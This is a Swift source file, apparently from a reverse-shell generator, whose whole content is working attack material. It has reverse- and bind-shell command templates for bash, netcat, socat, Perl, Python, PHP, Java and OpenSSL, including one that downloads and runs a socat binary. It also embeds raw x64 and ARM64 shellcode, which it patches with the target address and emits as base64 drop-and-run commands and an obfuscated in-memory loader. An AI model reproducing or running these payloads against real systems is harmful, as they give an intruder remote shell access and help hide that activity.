import Foundation

enum ShellTemplates {
    struct Category: Sendable {
        let name: String
        let templates: [String]
    }

    static let categories: [Category] = [
        Category(
            name: "Common",
            templates: [
                "bash -i >& /dev/tcp/{{ip}}/{{port}} 0>&1",
                "/bin/bash -i > /dev/tcp/{{ip}}/{{port}} 0<& 2>&1",
                "exec 5<>/dev/tcp/{{ip}}/{{port}};cat <&5 | while read line; do $line 2>&5 >&5; done",
                "exec /bin/sh 0</dev/tcp/{{ip}}/{{port}} 1>&0 2>&0",
                "0<&196;exec 196<>/dev/tcp/{{ip}}/{{port}}; sh <&196 >&196 2>&196",
                "nc -e /bin/bash {{ip}} {{port}}",
                "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {{ip}} {{port}} >/tmp/f",
                "rm f;mkfifo f;cat f|/bin/sh -i 2<&1|nc  {{ip}} {{port}} < f",
                #"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{{ip}}",{{port}}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'"#,
                "bash -c $@|bash 0 echo bash -i >& /dev/tcp/{{ip}}/{{port}} 0>&1"
            ]),
        Category(
            name: "Bash TCP",
            templates: [
                "bash -i >& /dev/tcp/{{ip}}/{{port}} 0>&1",
                "/bin/bash -i > /dev/tcp/{{ip}}/{{port}} 0<& 2>&1",
                "exec 5<>/dev/tcp/{{ip}}/{{port}};cat <&5 | while read line; do $line 2>&5 >&5; done",
                "exec /bin/sh 0</dev/tcp/{{ip}}/{{port}} 1>&0 2>&0",
                "0<&196;exec 196<>/dev/tcp/{{ip}}/{{port}}; sh <&196 >&196 2>&196"
            ]),
        Category(
            name: "Bash UDP",
            templates: [
                "sh -i >& /dev/udp/{{ip}}/{{port}} 0>&1",
                "nc -u -lvp {{port}}"
            ]),
        Category(
            name: "Netcat",
            templates: [
                "nc -e /bin/bash {{ip}} {{port}}",
                "nc -c bash {{ip}} {{port}}",
                "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {{ip}} {{port}} >/tmp/f",
                "rm f;mkfifo f;cat f|/bin/sh -i 2<&1|nc  {{ip}} {{port}} < f",
                "mknod backpipe p && nc {{ip}} {{port}} 0<backpipe | /bin/bash 1>backpipe",
                "rm -f /tmp/p; mknod /tmp/p p && nc {{ip}} {{port}} 0/tmp/p 2>&1",
                "rm -f x; mknod x p && nc {{ip}} {{port}} 0<x | /bin/bash 1>x"
            ]),
        Category(
            name: "Ncat",
            templates: [
                "ncat {{ip}} {{port}} -e /bin/bash",
                "ncat --udp {{ip}} {{port}} -e /bin/bash"
            ]),
        Category(
            name: "Telnet",
            templates: [
                "rm -f /tmp/p; mknod /tmp/p p && telnet {{ip}} {{port}} 0/tmp/p 2>&1",
                "telnet {{ip}} {{port}} | /bin/bash | telnet {{ip}} 100000000",
                "rm f;mkfifo f;cat f|/bin/sh -i 2>&1|telnet {{ip}} {{port}} > f",
                "rm -f x; mknod x p && telnet {{ip}} {{port}} 0<x | /bin/bash 1>x"
            ]),
        Category(
            name: "Socat",
            templates: [
                "/tmp/socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{{ip}}:{{port}}",
                #"socat tcp-connect:{{ip}}:{{port}} exec:"bash -li",pty,stderr,setsid,sigint,sane"#,
                "wget -q https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/socat -O /tmp/socat; chmod +x /tmp/socat; /tmp/socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{{ip}}:{{port}}",
                "socat file:`tty`,raw,echo=0 TCP-L:{{port}}"
            ]),
        Category(
            name: "Perl",
            templates: [
                #"perl -e 'use Socket;$i="{{ip}}";$p={{port}};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'"#,
                #"perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"{{ip}}:{{port}}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'"#,
                #"perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"{{ip}}:{{port}}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'"#
            ]),
        Category(
            name: "Python",
            templates: [
                #"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{{ip}}",{{port}}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'"#,
                #"export RHOST="{{ip}}";export RPORT={{port}};python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'"#,
                #"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{{ip}}",{{port}}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'"#,
                #"python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",{{port}},0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'"#
            ]),
        Category(
            name: "PHP",
            templates: [
                #"php -r '$sock=fsockopen("{{ip}}",{{port}});exec("/bin/sh -i <&3 >&3 2>&3");'"#,
                #"php -r '$s=fsockopen("{{ip}}",{{port}});$proc=proc_open("/bin/sh -i", array(0=>$s, 1=>$s, 2=>$s),$pipes);'"#,
                #"php -r '$s=fsockopen("{{ip}}",{{port}});shell_exec("/bin/sh -i <&3 >&3 2>&3");'"#,
                #"php -r '$s='{{ip}}';$p=443;@error_reporting(0);@ini_set("error_log",NULL);@ini_set("log_errors",0);@set_time_limit(0);umask(0);if($s=fsockopen($s,$p,$n,$n)){if($x=proc_open('/bin/sh$IFS-i',array(array('pipe','r'),array('pipe','w'),array('pipe','w')),$p,getcwd())){stream_set_blocking($p[0],0);stream_set_blocking($p[1],0);stream_set_blocking($p[2],0);stream_set_blocking($s,0);while(true){if(feof($s))die('connection/closed');if(feof($p[1]))die('shell/not/response');$r=array($s,$p[1],$p[2]);stream_select($r,$n,$n,null);if(in_array($s,$r))fwrite($p[0],fread($s,1024));if(in_array($p[1],$r))fwrite($s,fread($p[1],1024));if(in_array($p[2],$r))fwrite($s,fread($p[2],1024));}fclose($p[0]);fclose($p[1]);fclose($p[2]);proc_close($x);}else{die("proc_open/disabled");}}else{die("not/connect");}'"#
            ]),
        Category(
            name: "Java",
            templates: [
                """
                r = Runtime.getRuntime() 
                        p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/{{ip}}/{{port}};cat <&5 | while read line; do $line 2>&5 >&5; done"] as String[]) 
                        p.waitFor()
                """,
                """
                String host="{{ip}}"; 
                        int port={{port}}; 
                        String cmd="cmd.exe"; 
                        Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
                """
            ]),
        Category(
            name: "OpenSSL",
            templates: [
                "openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes",
                "openssl s_server -quiet -key key.pem -cert cert.pem -port {{port}}",
                "ncat --ssl -vv -l -p {{port}}",
                "mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect {{ip}}:{{port}} > /tmp/s; rm /tmp/s"
            ]),
        Category(
            name: "link",
            templates: ["https://www.lintstar.top/tools/Reverse-shell.html"])
    ]

    private static let arm64Reverse: [UInt8] = [
        127, 69, 76, 70, 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 183, 0, 1, 0, 0, 0, 120, 0, 64, 0, 0, 0, 0, 0, 64,
        0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 64, 0, 56, 0, 1, 0, 64, 0, 0, 0, 0, 0, 1, 0, 0, 0, 5,
        0, 0, 0, 120, 0, 0, 0, 0, 0, 0, 0, 120, 0, 64, 0, 0, 0, 0, 0, 120, 0, 64, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 0, 0,
        0, 0, 2, 0, 0, 0, 0, 0, 0, 0, 16, 0, 0, 0, 0, 0, 0, 226, 3, 31, 170, 33, 0, 128, 210, 64, 0, 128, 210, 200,
        24, 128, 210, 1, 0, 0, 212, 244, 3, 0, 170, 65, 2, 0, 16, 2, 2, 128, 210, 104, 25, 128, 210, 1, 0, 0, 212, 83,
        0, 128, 210, 224, 3, 20, 170, 225, 3, 19, 170, 226, 3, 31, 170, 8, 3, 128, 210, 1, 0, 0, 212, 115, 6, 0, 241,
        74, 255, 255, 84, 2, 0, 128, 210, 32, 1, 0, 16, 168, 27, 128, 210, 224, 15, 31, 248, 225, 3, 0, 145, 1, 0, 0,
        212, 2, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 47, 98, 105, 110, 47, 115, 104, 0
    ]

    private static let arm64Bind: [UInt8] = [
        127, 69, 76, 70, 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 183, 0, 1, 0, 0, 0, 120, 0, 64, 0, 0, 0, 0, 0, 64,
        0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 64, 0, 56, 0, 1, 0, 64, 0, 0, 0, 0, 0, 1, 0, 0, 0, 5,
        0, 0, 0, 120, 0, 0, 0, 0, 0, 0, 0, 120, 0, 64, 0, 0, 0, 0, 0, 120, 0, 64, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 0, 0,
        0, 0, 2, 0, 0, 0, 0, 0, 0, 0, 16, 0, 0, 0, 0, 0, 0, 226, 3, 31, 170, 33, 0, 128, 210, 64, 0, 128, 210, 200,
        24, 128, 210, 1, 0, 0, 212, 244, 3, 0, 170, 224, 3, 20, 170, 129, 3, 0, 16, 2, 2, 128, 210, 8, 25, 128, 210,
        1, 0, 0, 212, 224, 3, 20, 170, 33, 0, 128, 210, 40, 25, 128, 210, 1, 0, 0, 212, 224, 3, 20, 170, 225, 3, 31,
        170, 226, 3, 31, 170, 72, 25, 128, 210, 1, 0, 0, 212, 244, 3, 0, 170, 83, 0, 128, 210, 224, 3, 20, 170, 225,
        3, 19, 170, 226, 3, 31, 170, 8, 3, 128, 210, 1, 0, 0, 212, 115, 6, 0, 241, 74, 255, 255, 84, 2, 0, 128, 210,
        32, 1, 0, 16, 168, 27, 128, 210, 224, 15, 31, 248, 225, 3, 0, 145, 1, 0, 0, 212, 2, 0, 0, 0, 0, 0, 0, 0, 0, 0,
        0, 0, 0, 0, 0, 0, 47, 98, 105, 110, 47, 115, 104, 0
    ]

    private static let x64Bind: [UInt8] = [
        127, 69, 76, 70, 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 62, 0, 1, 0, 0, 0, 120, 0, 64, 0, 0, 0, 0, 0, 64,
        0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 64, 0, 56, 0, 1, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 7,
        0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 64, 0, 0, 0, 0, 0, 0, 0, 64, 0, 0, 0, 0, 0, 206, 0, 0, 0, 0, 0, 0, 0,
        36, 1, 0, 0, 0, 0, 0, 0, 0, 16, 0, 0, 0, 0, 0, 0, 106, 41, 88, 153, 106, 2, 95, 106, 1, 94, 15, 5, 72, 151,
        82, 199, 4, 36, 2, 0, 34, 184, 72, 137, 230, 106, 16, 90, 106, 49, 88, 15, 5, 106, 50, 88, 15, 5, 72, 49, 246,
        106, 43, 88, 15, 5, 72, 151, 106, 3, 94, 72, 255, 206, 106, 33, 88, 15, 5, 117, 246, 106, 59, 88, 153, 72,
        187, 47, 98, 105, 110, 47, 115, 104, 0, 83, 72, 137, 231, 82, 87, 72, 137, 230, 15, 5
    ]

    private static let x64Reverse: [UInt8] = [
        127, 69, 76, 70, 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 2, 0, 62, 0, 1, 0, 0, 0, 120, 0, 64, 0, 0, 0, 0, 0, 64,
        0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 64, 0, 56, 0, 1, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 5,
        0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 64, 0, 0, 0, 0, 0, 0, 0, 64, 0, 0, 0, 0, 0, 195, 0, 0, 0, 0, 0, 0, 0,
        195, 0, 0, 0, 0, 0, 0, 0, 0, 16, 0, 0, 0, 0, 0, 0, 106, 41, 88, 153, 106, 2, 95, 106, 1, 94, 15, 5, 72, 151,
        72, 185, 2, 0, 30, 97, 127, 0, 0, 1, 81, 72, 137, 230, 106, 16, 90, 106, 42, 88, 15, 5, 106, 3, 94, 72, 255,
        206, 106, 33, 88, 15, 5, 117, 246, 106, 59, 88, 153, 72, 187, 47, 98, 105, 110, 47, 115, 104, 0, 83, 72, 137,
        231, 82, 87, 72, 137, 230, 15, 5, 195
    ]

    static func commands(for categoryName: String, ip: String, port: String) -> [String] {
        let base: [String]
        if categoryName == "All" {
            base = categories.flatMap(\.templates)
        } else {
            base = categories.first(where: { $0.name == categoryName })?.templates ?? categories[0].templates
        }
        var results = base.map {
            $0.replacingOccurrences(of: "{{ip}}", with: ip)
                .replacingOccurrences(of: "{{port}}", with: port)
        }
        results.append(contentsOf: memCommands(ip: ip, port: port))
        results.append(javaBase64Command(ip: ip, port: port))
        return results
    }

    private static func memCommands(ip: String, port: String) -> [String] {
        let portNum = Int(port) ?? 0
        let hi = UInt8((portNum >> 8) & 0xff)
        let lo = UInt8(portNum & 0xff)

        if ip == "0" {
            var x64 = x64Bind
            x64[140] = hi
            x64[141] = lo
            let x64Cmd = "echo \(Data(x64).base64EncodedString())|base64 -d>/tmp/t;chmod +x /tmp/t;setsid setsid /tmp/t;sleep 1;rm -rf /tmp/t"

            var arm = arm64Bind
            arm[262] = hi
            arm[263] = lo
            let armCmd = "echo \(Data(arm).base64EncodedString())|base64 -d>/tmp/t;chmod +x /tmp/t;setsid setsid /tmp/t;sleep 1;rm -rf /tmp/t"
            return [x64Cmd, armCmd]
        }

        let octets = ip.split(separator: ".").map { UInt8(Int($0) ?? 0) }
        guard octets.count == 4 else { return [] }

        var x64 = x64Reverse
        x64[138] = hi
        x64[139] = lo
        for i in 0..<4 { x64[140 + i] = octets[i] }
        let x64Cmd = "echo \(Data(x64).base64EncodedString())|base64 -d>/tmp/t;chmod +x /tmp/t;setsid setsid /tmp/t;sleep 1;rm -rf /tmp/t"

        var arm = arm64Reverse
        arm[218] = hi
        arm[219] = lo
        for i in 0..<4 { arm[220 + i] = octets[i] }
        let armCmd = "echo \(Data(arm).base64EncodedString())|base64 -d>/tmp/t;chmod +x /tmp/t;setsid setsid /tmp/t;sleep 1;rm -rf /tmp/t"

        let portHex = String(format: "%04x", portNum & 0xffff)
        let ipHex = octets.map { String(format: "%02x", $0) }.joined()
        let loaderCmd =
            "echo H4sIAK2ugWIAA41SXW+CMBR951fcsE7hoWlB51CHybLEZM97FEOgH8omSKgaF+d/X4ugzodtfem97bn3nHNbma1EkeQiJGlWEM4tUfAsKRz3AIIt14ALQAdv5PVH/rEO/DagTRA0+6DZW2QLNLgxHC3FQrsf9DxG+0EwZIOUUr+OHlPqe1TSBxu9vYyTii1D5GyNKMC5O1Ys1hL1UVllxUbCPfUGe0COgw53ih2BgO+6rrXjah0nnFca6dA9chaVKAFPwZ6Zq7kNpKzWjCBE8qRU8AVsuwHMu7gLWHqmxXteGolpYCPnNAa4ZT2zuK4tpaC2sXUGIcV0XyU4dBWJnBnFw2c8nUcHPzpGLomifeSRxWv3RHUp09k/6yqRcFCfiiWrVZwVcg1PjS8lVpI0N1Y7B+3DPCL6UXF2Dsb50DgXe8GgN7nqlIvcunKli5BORFXGgGTzZyBVoadli4/wMhiYdHrgTwgXO1JstZamdwf/wXIawu8sNUG9blm+Ac3Sq1/IAgAA |base64 -d | gunzip | SC=6a2958996a025f6a015e0f05489748b90200"
            + portHex + ipHex
            + "514889e66a105a6a2a580f056a035e48ffce6a21580f0575f66a3b589948bb2f62696e2f736800534889e752574889e60f05c3 bash"

        return [x64Cmd, armCmd, loaderCmd]
    }

    private static func javaBase64Command(ip: String, port: String) -> String {
        let cmd = categories[0].templates[0]
            .replacingOccurrences(of: "{{ip}}", with: ip)
            .replacingOccurrences(of: "{{port}}", with: port)
        let encoded = Data(cmd.utf8).base64EncodedString()
        return "bash -c {echo,\(encoded)}|{base64,-d}|{bash,-i}"
    }
}
